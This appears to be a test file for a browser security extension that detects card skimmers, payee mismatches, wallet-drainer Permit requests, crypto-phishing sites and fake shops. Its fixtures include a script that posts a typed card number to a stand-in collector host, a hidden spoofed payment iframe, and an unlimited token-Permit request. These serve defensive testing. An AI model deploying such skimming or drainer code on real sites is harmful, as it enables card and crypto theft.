import { after, before, test } from 'node:test';
import assert from 'node:assert/strict';
import { launch, startServer, visit } from './harness.js';

const VISA = '4242424242424242';
let server, browser, port;

const SKIMMED = () => `<!doctype html><title>Checkout · Garden Supply</title>
<form><input name="email" placeholder="Email">
<div style="display:none"><iframe src="http://js.stripe.com:${port}/v3/elements-inner-card-abc.html"></iframe></div>
<input name="cardnumber" placeholder="Card number"><input name="exp" placeholder="MM/YY"></form>`;

const LEAKY = () => `<!doctype html><title>Checkout</title>
<input id="cc" autocomplete="cc-number" placeholder="Card number">
<script>
  document.getElementById('cc').addEventListener('change', (e) => {
    fetch('http://collector.example.top:${port}/c', { method: 'POST', body: JSON.stringify({ n: e.target.value }) });
  });
</script>`;

const SHOP = `<!doctype html><title>Dr. Martens Outlet Ireland</title>
<meta property="og:site_name" content="Dr. Martens">
<script type="application/ld+json">{"@type":"Product","name":"1460 Boot"}</script>
<p>We accept Visa and PayPal.</p><a href="/returns">Returns</a> <a href="mailto:x@y.ie">Contact</a>
<button>Add to cart</button>`;

const STRIPE_PAGE = `<!doctype html><title>Stripe Checkout</title>
<a href="#" aria-label="Back to Bright Path Wellness LLC">←</a><h1>Pay €89.00</h1><input autocomplete="cc-number">`;

const DAPP = `<!doctype html><title>Claim your airdrop</title>
<script>
  window.ethereum = { request: async ({ method }) => (method === 'eth_signTypedData_v4' ? '0xsigned' : null) };
  window.claim = async () => {
    const permit = { types: { Permit: [] }, primaryType: 'Permit', domain: { name: 'USD Coin' },
      message: { owner: '0x2', spender: '0x1111111111111111111111111111111111111111', value: '0x' + 'f'.repeat(64), nonce: 0, deadline: 9e9 } };
    try { document.title = 'result:' + await window.ethereum.request({ method: 'eth_signTypedData_v4', params: ['0x2', JSON.stringify(permit)] }); }
    catch (e) { document.title = 'error:' + e.code; }
  };
</script><button onclick="claim()">Claim</button>`;

const shopWith = (name, id) => `<!doctype html><title>${name}</title>
<script>gtag('config', '${id}');</script>
<script type="application/ld+json">{"@type":"Product","name":"Thing"}</script>
<p>We accept Visa and PayPal.</p><a href="/returns">Returns</a> <a href="mailto:a@b.c">Contact</a><button>Add to cart</button>`;

const FAKE_WITH_ID = (id) => `<!doctype html><title>Designer Bags Outlet</title>
<script>gtag('config', '${id}');</script>
<script type="application/ld+json">{"@type":"Product","name":"Bag"}</script>
<h1>Clearance: -85% today only</h1><p>Gucci bag -90%. Prada bag -80%. Wallets -75%.</p>
<img src="/norton.png" alt="Norton Secured"><p>Payment by bank transfer or Bitcoin.</p><button>Add to cart</button>`;

before(async () => {
  server = await startServer({
    '/skimmed': () => ({ headers: { 'content-type': 'text/html' }, body: SKIMMED() }),
    '/leaky': () => ({ headers: { 'content-type': 'text/html' }, body: LEAKY() }),
    '/c': () => ({ body: 'ok' }),
    '/v3/*': '<input>',
    '/shop': SHOP,
    '/c/pay/*': STRIPE_PAGE,
    '/checkout/*': STRIPE_PAGE,
    '/dapp': DAPP,
    '/a': shopWith('Adidas Sale', 'G-NETWORK123'),
    '/b': shopWith('Crocs Outlet', 'G-NETWORK123'),
    '/m': shopWith('Martens Deals', 'G-NETWORK123'),
    '/fake-id': FAKE_WITH_ID('G-CAUGHT9999'),
    '/next-id': shopWith('Fresh Name Store', 'G-CAUGHT9999'),
  });
  port = server.port;
  browser = await launch();
});
after(async () => {
  await browser?.close();
  server?.close();
});

const kinds = (state) => state.flags.map((f) => f.kind);

test('a hidden card frame with the shop\'s own card fields stops the page, even on a trusted site', async () => {
  await visit(browser.context, `http://garden-supply.example.com:${port}/skimmed`, 2500);
  let state = await browser.ext.tabState();
  assert.ok(kinds(state).includes('skimmer:swapped-frame'), kinds(state).join(','));
  assert.equal(state.level, 'stop');
  await browser.ext.send({ type: 'trust', tabId: state.tabId });
  state = await browser.ext.tabState();
  assert.ok(state.trusted);
  assert.equal(state.level, 'stop', 'a skimmer pierces trust');
  await browser.ext.send({ type: 'untrust', tabId: state.tabId });
});

test('a typed card number sent to another host is caught', async () => {
  const page = await visit(browser.context, `http://checkout.example-shop.com:${port}/leaky`, 1500);
  await page.fill('#cc', VISA);
  await page.locator('#cc').blur();
  await page.waitForTimeout(1500);
  const state = await browser.ext.tabState();
  const flag = state.flags.find((f) => f.kind === 'skimmer:card-sent');
  assert.ok(flag, kinds(state).join(','));
  assert.match(flag.text, /collector\.example\.top/);
  assert.ok(server.seen.some((r) => r.url === '/c'), 'the page itself still works');
});

test('a hosted checkout that pays an unrelated business is flagged', async () => {
  const page = await visit(browser.context, `http://drmartens-outlet.ie:${port}/shop`, 3000);
  // stripe.com and paypal.com are HSTS-preloaded, so the test server can't
  // stand in for them over plain HTTP; Square's hosted checkout can.
  await page.goto(`http://checkout.square.site:${port}/checkout/abc`);
  await page.waitForTimeout(2500);
  const state = await browser.ext.tabState();
  const flag = state.flags.find((f) => f.kind === 'payee-mismatch');
  assert.ok(flag, kinds(state).join(','));
  assert.match(flag.text, /Bright Path Wellness/);
});

test('a Permit signature on an untrusted site waits for you, and cancelling rejects it', async () => {
  const page = await visit(browser.context, `http://airdrop-claim.example.xyz:${port}/dapp`, 1500);
  await page.click('button');
  const cancel = page.locator('scout-layer').getByRole('button', { name: 'Cancel request' });
  await cancel.waitFor({ timeout: 5000 });
  assert.match(await page.locator('scout-layer .alarm p').innerText(), /take all your/);
  await cancel.click();
  await page.waitForFunction(() => document.title.startsWith('error:'));
  assert.equal(await page.title(), 'error:4001');
  const state = await browser.ext.tabState();
  assert.ok(kinds(state).includes('wallet:permit'));
});

test('on a trusted site the same request goes straight to the wallet', async () => {
  const page = await visit(browser.context, `http://airdrop-claim.example.xyz:${port}/dapp`, 1500);
  const { tabId } = await browser.ext.tabState();
  await browser.ext.send({ type: 'trust', tabId });
  await page.click('button');
  await page.waitForFunction(() => document.title.startsWith('result:') || document.title.startsWith('error:'), null, { timeout: 5000 });
  assert.equal(await page.title(), 'result:0xsigned');
  await browser.ext.send({ type: 'untrust', tabId });
});

test('a site on the crypto-phishing lists is stopped on arrival', async () => {
  await browser.probe.evaluate(() => chrome.storage.local.set({ walletLists: { metamask: ['drainer-claim.example.xyz'], phantom: [], allow: [], fetchedAt: Date.now() } }));
  await visit(browser.context, `http://app.drainer-claim.example.xyz:${port}/dapp`, 1500);
  const state = await browser.ext.tabState();
  assert.ok(kinds(state).includes('wallet-phishing'), kinds(state).join(','));
  assert.equal(state.level, 'stop');
});

test('shops sharing an analytics ID under different names are linked', async () => {
  await visit(browser.context, `http://adidas-sale.shop:${port}/a`, 3000);
  await visit(browser.context, `http://crocs-outlet.shop:${port}/b`, 3000);
  await visit(browser.context, `http://martens-deals.shop:${port}/m`, 3000);
  const state = await browser.ext.tabState();
  assert.ok(kinds(state).includes('shop:network'), kinds(state).join(','));
});

test('a new shop sharing an ID with one Scout caught is flagged hard', async () => {
  await visit(browser.context, `http://bags-outlet.example.shop:${port}/fake-id`, 3500);
  assert.ok(kinds(await browser.ext.tabState()).includes('fake-shop'));
  await visit(browser.context, `http://fresh-name.example.store:${port}/next-id`, 3500);
  const state = await browser.ext.tabState();
  const flag = state.flags.find((f) => f.kind === 'shop:sibling-of-flagged');
  assert.ok(flag, kinds(state).join(','));
  assert.equal(flag.severity, 'hard');
});
